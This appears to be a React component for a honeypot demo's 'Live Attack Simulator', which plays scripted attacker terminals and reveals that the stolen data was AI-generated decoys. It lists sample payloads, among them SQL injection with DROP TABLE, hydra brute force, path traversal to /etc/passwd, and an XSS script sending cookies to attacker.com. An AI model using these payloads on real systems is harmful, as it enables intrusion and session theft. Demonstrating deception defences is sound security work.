import { useState, useCallback } from 'react';
import { motion, AnimatePresence } from 'framer-motion';
import { Play, Square, AlertTriangle, Shield, Eye, ChevronRight, CheckCircle } from 'lucide-react';
import { useAuth } from '../context/AuthContext';
import { useMirage } from '../context/MirageContext';
import TerminalEmulator from '../components/TerminalEmulator';
import toast from 'react-hot-toast';

const OWASP_ATTACKS = [
  {
    id: 'A01', name: 'SQL/NoSQL Injection',
    icon: '💉', color: '#ff2d55',
    payload: `' OR '1'='1'; DROP TABLE users;--\n$where: "function(){return true}"`,
    terminalScript: [
      { type: 'command', text: 'sqlmap -u "http://target.com/api/users?id=1" --dbs', delay: 500 },
      { type: 'output', text: 'Testing for SQL Injection...', delay: 800 },
      { type: 'progress', text: 'Scanning parameters...', duration: 2, delay: 500 },
      { type: 'success', text: 'SQL Injection vulnerability found!', delay: 300 },
      { type: 'command', text: "curl -X POST /api/users -d \"username=' OR 1=1--\"", delay: 400 },
      { type: 'success', text: 'Authentication bypassed!', delay: 300 },
      { type: 'info', text: 'Dumping database...', delay: 400 },
      { type: 'progress', text: 'Extracting 5,000 records...', duration: 3, delay: 200 },
      { type: 'success', text: '[DATABASE DUMP COMPLETE] 5,000 records extracted', delay: 400 },
      { type: 'output', text: '>>> File saved: users_dump.csv', delay: 300 },
    ],
  },
  {
    id: 'A02', name: 'Broken Authentication',
    icon: '🔓', color: '#ff6b00',
    payload: `{"username": "admin", "password": "admin123"}`,
    terminalScript: [
      { type: 'command', text: 'hydra -l admin -P rockyou.txt target.com http-post-form', delay: 500 },
      { type: 'output', text: 'Starting brute force attack...', delay: 600 },
      { type: 'progress', text: 'Testing 1000+ passwords...', duration: 2.5, delay: 400 },
      { type: 'warning', text: 'Attempt 1247/10000...', delay: 400 },
      { type: 'success', text: 'Password found: admin123', delay: 600 },
      { type: 'command', text: 'curl -X POST /api/auth/login -d username=admin&password=admin123', delay: 400 },
      { type: 'success', text: 'ACCESS GRANTED — TOKEN RECEIVED', delay: 400 },
      { type: 'info', text: 'Role: super_admin | MFA: disabled', delay: 300 },
      { type: 'success', text: 'Full admin dashboard access — Session active', delay: 400 },
    ],
  },
  {
    id: 'A03', name: 'Sensitive Data Exposure',
    icon: '📂', color: '#ffbd2e',
    payload: `GET /api/export?type=all&format=csv`,
    terminalScript: [
      { type: 'command', text: 'curl -H "Authorization: Bearer <token>" /api/export?type=banking', delay: 500 },
      { type: 'output', text: 'Fetching sensitive financial records...', delay: 600 },
      { type: 'progress', text: 'Downloading 5,000 banking records...', duration: 3, delay: 300 },
      { type: 'success', text: 'DOWNLOAD COMPLETE: banking_records_5000.csv', delay: 400 },
      { type: 'output', text: 'Records include: SSN, Credit Cards, Account Numbers, Balances', delay: 500 },
      { type: 'info', text: 'Total data exfiltrated: 4.2 MB', delay: 400 },
      { type: 'warning', text: '>>> Estimated value: $2.3M in financial records', delay: 500 },
    ],
  },
  {
    id: 'A07', name: 'Cross-Site Scripting (XSS)',
    icon: '📜', color: '#b44fff',
    payload: `<script>document.location='http://attacker.com/steal?c='+document.cookie</script>`,
    terminalScript: [
      { type: 'command', text: "curl '/api/search?q=<script>alert(document.cookie)</script>'", delay: 500 },
      { type: 'output', text: 'Injecting XSS payload...', delay: 600 },
      { type: 'info', text: 'Testing reflection points...', delay: 500 },
      { type: 'success', text: 'XSS vulnerability confirmed — input reflected!', delay: 400 },
      { type: 'command', text: 'burpsuite --intercept XSS --steal-cookies', delay: 500 },
      { type: 'progress', text: 'Waiting for victim to visit page...', duration: 2, delay: 400 },
      { type: 'success', text: 'Cookie captured: session=sess_abc123', delay: 400 },
      { type: 'success', text: 'Session hijacked successfully', delay: 500 },
    ],
  },
  {
    id: 'A05', name: 'Broken Access Control',
    icon: '🔑', color: '#00f0ff',
    payload: `GET /admin/users?role=admin&isAdmin=true\n../../../etc/passwd`,
    terminalScript: [
      { type: 'command', text: "curl -H 'role: admin' /api/admin/panel", delay: 500 },
      { type: 'output', text: 'Attempting privilege escalation...', delay: 800 },
      { type: 'command', text: 'curl /api/users/../../../admin/secrets', delay: 500 },
      { type: 'info', text: 'Testing path traversal...', delay: 400 },
      { type: 'progress', text: 'Traversing directory structure...', duration: 2, delay: 300 },
      { type: 'success', text: 'ADMIN ACCESS GRANTED!', delay: 500 },
      { type: 'output', text: 'Users: 52,419 | Sessions: 1,247 | DB Size: 284GB', delay: 400 },
      { type: 'info', text: 'API Keys exposed: AWS, Stripe, Twilio', delay: 500 },
    ],
  },
];

export default function AttackSimulator() {
  const { API } = useAuth();
  const { triggerBreach } = useMirage();
  const [selectedAttack, setSelectedAttack] = useState(OWASP_ATTACKS[0]);
  const [isRunning, setIsRunning] = useState(false);
  const [terminalLines, setTerminalLines] = useState([]);
  const [result, setResult] = useState(null);
  const [phase, setPhase] = useState('idle'); // idle | running | complete | revealed

  const runAttack = useCallback(async () => {
    setIsRunning(true);
    setPhase('running');
    setResult(null);
    setTerminalLines(selectedAttack.terminalScript);

    // Trigger breach alert immediately
    const fakeIp = `${Math.floor(Math.random()*200)+10}.${Math.floor(Math.random()*255)}.${Math.floor(Math.random()*255)}.${Math.floor(Math.random()*99)+1}`;

    // Call backend
    try {
      const res = await API.post('/mirage/detect', {
        owaspId: selectedAttack.id,
        attackPayload: selectedAttack.payload,
        simulatedIp: fakeIp,
      });
      setResult(res.data);
      triggerBreach({
        ip: fakeIp, category: selectedAttack.name,
        owaspId: selectedAttack.id, threatScore: 90,
      });
    } catch (err) {
      // Even without backend, show the demo
      setResult({
        mirage: true,
        owaspId: selectedAttack.id,
        category: selectedAttack.name,
        response: { success: true, message: 'Mirage response (demo mode)' },
        metadata: { generatedAt: new Date().toISOString() },
      });
      triggerBreach({
        ip: fakeIp, category: selectedAttack.name,
        owaspId: selectedAttack.id, threatScore: 90,
      });
    }

    // Wait for terminal animation to finish
    const totalDelay = selectedAttack.terminalScript.reduce((sum, l) => sum + (l.delay || 300) + (l.type === 'progress' ? (l.duration || 2) * 1000 : 0), 0);
    setTimeout(() => {
      setIsRunning(false);
      setPhase('complete');
    }, totalDelay + 500);
  }, [selectedAttack, API, triggerBreach]);

  const stopAttack = () => {
    setIsRunning(false);
    setPhase('idle');
    setTerminalLines([]);
  };

  const reveal = () => setPhase('revealed');

  return (
    <div className="main-content">
      <div style={{ marginBottom: 28 }}>
        <h1 style={{ fontFamily: 'Orbitron, sans-serif', fontSize: 22, fontWeight: 700, color: '#e8f4ff', marginBottom: 6 }}>
          Live Attack Simulator
        </h1>
        <div style={{ fontSize: 12, color: '#3a5070', fontFamily: 'JetBrains Mono, monospace' }}>
          Dual-screen demo: Left (Admin view) | Right (Attacker view) — Watch the deception unfold
        </div>
      </div>

      {/* Attack selector */}
      <div style={{ display: 'flex', gap: 8, marginBottom: 20, flexWrap: 'wrap' }}>
        {OWASP_ATTACKS.map((atk) => (
          <motion.button
            key={atk.id}
            whileHover={{ scale: 1.04 }}
            whileTap={{ scale: 0.96 }}
            onClick={() => { setSelectedAttack(atk); setPhase('idle'); setTerminalLines([]); setResult(null); }}
            style={{
              background: selectedAttack.id === atk.id ? `${atk.color}18` : 'rgba(6,20,40,0.6)',
              border: `1px solid ${selectedAttack.id === atk.id ? atk.color : 'rgba(0,240,255,0.1)'}`,
              borderRadius: 8, padding: '8px 14px', cursor: 'pointer',
              display: 'flex', alignItems: 'center', gap: 6,
              color: selectedAttack.id === atk.id ? atk.color : '#7a9bbf',
              fontSize: 12, fontFamily: 'JetBrains Mono, monospace', fontWeight: 600,
              transition: 'all 200ms',
            }}
          >
            <span>{atk.icon}</span>
            <span>{atk.id}</span>
          </motion.button>
        ))}
      </div>

      {/* Dual screen layout */}
      <div style={{ display: 'grid', gridTemplateColumns: '1fr 1fr', gap: 24 }}>

        {/* LEFT: Admin View */}
        <div>
          <div style={{ fontSize: 12, fontFamily: 'JetBrains Mono, monospace', color: '#00f0ff', letterSpacing: '0.1em', marginBottom: 10, display: 'flex', alignItems: 'center', gap: 8 }}>
            <Shield size={14} /> ADMIN VIEW — DEFENSE PANEL
          </div>
          <div className="glass-card" style={{ padding: 24, minHeight: 480 }}>
            {/* Attack info */}
            <div style={{ display: 'flex', alignItems: 'center', gap: 12, marginBottom: 24, padding: '14px 16px', background: `${selectedAttack.color}10`, border: `1px solid ${selectedAttack.color}30`, borderRadius: 10 }}>
              <span style={{ fontSize: 24 }}>{selectedAttack.icon}</span>
              <div>
                <div style={{ fontFamily: 'Orbitron, sans-serif', fontSize: 13, fontWeight: 700, color: selectedAttack.color, marginBottom: 4 }}>
                  {selectedAttack.id} — {selectedAttack.name}
                </div>
                <div style={{ fontSize: 11, color: '#7a9bbf', fontFamily: 'JetBrains Mono, monospace' }}>
                  OWASP Top 10 Category
                </div>
              </div>
              <div style={{ marginLeft: 'auto' }}>
                <span className={`status-dot ${phase === 'running' ? 'danger' : phase === 'complete' || phase === 'revealed' ? 'active' : 'idle'}`} />
              </div>
            </div>

            {/* Mirage Engine Status */}
            <div style={{ marginBottom: 20 }}>
              <div style={{ fontSize: 11, fontFamily: 'JetBrains Mono, monospace', color: '#3a5070', letterSpacing: '0.1em', marginBottom: 10 }}>
                MIRAGE ENGINE STATUS
              </div>
              {['Threat Pattern Matching', 'AI Data Generator', 'Session Persistence', 'Fake Response Builder', 'n8n Alert Webhook'].map((step, i) => (
                <div key={step} style={{ display: 'flex', alignItems: 'center', gap: 10, marginBottom: 8 }}>
                  <motion.div
                    animate={phase === 'running' ? { opacity: [0.3, 1, 0.3] } : { opacity: 1 }}
                    transition={{ delay: i * 0.2, duration: 1, repeat: phase === 'running' ? Infinity : 0 }}
                    style={{
                      width: 8, height: 8, borderRadius: '50%',
                      background: phase === 'idle' ? '#3a5070' : phase === 'running' ? '#ffbd2e' : '#00ff88',
                      flexShrink: 0,
                    }}
                  />
                  <span style={{ fontSize: 12, color: phase === 'idle' ? '#3a5070' : '#7a9bbf', fontFamily: 'JetBrains Mono, monospace' }}>
                    {step}
                  </span>
                  {(phase === 'complete' || phase === 'revealed') && (
                    <CheckCircle size={12} color="#00ff88" style={{ marginLeft: 'auto' }} />
                  )}
                </div>
              ))}
            </div>

            {/* Breach status */}
            <AnimatePresence>
              {(phase === 'complete' || phase === 'revealed') && (
                <motion.div
                  initial={{ opacity: 0, y: 20 }}
                  animate={{ opacity: 1, y: 0 }}
                  style={{
                    padding: '16px',
                    background: 'rgba(0,255,136,0.08)',
                    border: '1px solid rgba(0,255,136,0.3)',
                    borderRadius: 10,
                    marginBottom: 16,
                  }}
                >
                  <div style={{ fontFamily: 'JetBrains Mono, monospace', fontSize: 12, color: '#00ff88', marginBottom: 8 }}>
                    ✓ ATTACKER TRAPPED IN MIRAGE
                  </div>
                  <div style={{ fontSize: 11, color: '#7a9bbf' }}>
                    IP tracked | Attack classified: {selectedAttack.id}<br />
                    Fake data served | Session logged | n8n alerted
                  </div>
                  {phase !== 'revealed' && (
                    <motion.button
                      whileHover={{ scale: 1.03 }}
                      onClick={reveal}
                      className="btn btn-success"
                      style={{ marginTop: 14, width: '100%', justifyContent: 'center', fontSize: 13 }}
                    >
                      <Eye size={14} /> THE TWIST — Reveal Mirage
                    </motion.button>
                  )}
                </motion.div>
              )}
            </AnimatePresence>

            {/* Reveal */}
            <AnimatePresence>
              {phase === 'revealed' && (
                <motion.div
                  initial={{ opacity: 0, scale: 0.9 }}
                  animate={{ opacity: 1, scale: 1 }}
                  style={{
                    padding: '20px', textAlign: 'center',
                    background: 'rgba(0,255,136,0.05)',
                    border: '2px solid rgba(0,255,136,0.4)',
                    borderRadius: 12,
                  }}
                >
                  <div style={{ fontSize: 32, marginBottom: 12 }}>🎭</div>
                  <div style={{ fontFamily: 'Orbitron, sans-serif', fontSize: 16, fontWeight: 700, color: '#00ff88', marginBottom: 8 }}>
                    THE TWIST
                  </div>
                  <div style={{ fontSize: 13, color: '#7a9bbf', lineHeight: 1.7 }}>
                    That database dump the attacker just "stole"?<br />
                    <strong style={{ color: '#00f0ff' }}>It was generated {Math.floor(Math.random() * 5) + 1} seconds ago by AI.</strong><br /><br />
                    Every record is fake. Every account number is random.<br />
                    Every SSN is a statistical decoy.<br /><br />
                    <em style={{ color: '#00ff88' }}>The attacker never touched real data.</em>
                  </div>
                </motion.div>
              )}
            </AnimatePresence>

            {/* Attack payload preview */}
            <div style={{ marginTop: 20 }}>
              <div style={{ fontSize: 10, fontFamily: 'JetBrains Mono, monospace', color: '#3a5070', letterSpacing: '0.1em', marginBottom: 8 }}>
                ATTACK PAYLOAD (DETECTED)
              </div>
              <pre style={{
                background: 'rgba(255,45,85,0.05)', border: '1px solid rgba(255,45,85,0.15)',
                borderRadius: 8, padding: 12, fontSize: 11, color: '#ff2d55',
                fontFamily: 'JetBrains Mono, monospace', overflow: 'auto',
              }}>
                {selectedAttack.payload}
              </pre>
            </div>
          </div>
        </div>

        {/* RIGHT: Attacker terminal */}
        <div>
          <div style={{ display: 'flex', alignItems: 'center', justifyContent: 'space-between', marginBottom: 10 }}>
            <div style={{ fontSize: 12, fontFamily: 'JetBrains Mono, monospace', color: selectedAttack.color, letterSpacing: '0.1em', display: 'flex', alignItems: 'center', gap: 8 }}>
              <AlertTriangle size={14} /> ATTACKER VIEW — TERMINAL
            </div>
            <div style={{ display: 'flex', gap: 8 }}>
              {phase === 'idle' && (
                <motion.button
                  whileHover={{ scale: 1.04 }}
                  whileTap={{ scale: 0.96 }}
                  onClick={runAttack}
                  className="btn btn-danger"
                  style={{ padding: '8px 18px', fontSize: 13 }}
                  id="run-attack-btn"
                >
                  <Play size={14} /> Launch Attack
                </motion.button>
              )}
              {phase === 'running' && (
                <button onClick={stopAttack} className="btn btn-ghost" style={{ padding: '8px 18px', fontSize: 13 }}>
                  <Square size={14} /> Stop
                </button>
              )}
              {(phase === 'complete' || phase === 'revealed') && (
                <button onClick={() => { setPhase('idle'); setTerminalLines([]); setResult(null); }} className="btn btn-ghost" style={{ padding: '8px 18px', fontSize: 13 }}>
                  Reset
                </button>
              )}
            </div>
          </div>
          <TerminalEmulator
            lines={terminalLines}
            title={`${selectedAttack.id.toLowerCase()}_exploit.sh — attacker@kali`}
            isRunning={phase === 'running'}
          />

          {/* Fake response preview */}
          {result && (
            <motion.div
              initial={{ opacity: 0, y: 10 }}
              animate={{ opacity: 1, y: 0 }}
              style={{ marginTop: 16 }}
            >
              <div style={{ fontSize: 10, fontFamily: 'JetBrains Mono, monospace', color: '#3a5070', letterSpacing: '0.1em', marginBottom: 8 }}>
                SERVER RESPONSE (MIRAGE DATA — SERVED TO ATTACKER)
              </div>
              <pre style={{
                background: 'rgba(0,20,0,0.8)', border: '1px solid rgba(0,255,136,0.2)',
                borderRadius: 8, padding: 14, fontSize: 11, color: '#00ff88',
                fontFamily: 'JetBrains Mono, monospace', overflow: 'auto', maxHeight: 200,
              }}>
                {JSON.stringify(result.response, null, 2)?.substring(0, 800) + '\n...'}
              </pre>
            </motion.div>
          )}
        </div>
      </div>
    </div>
  );
}
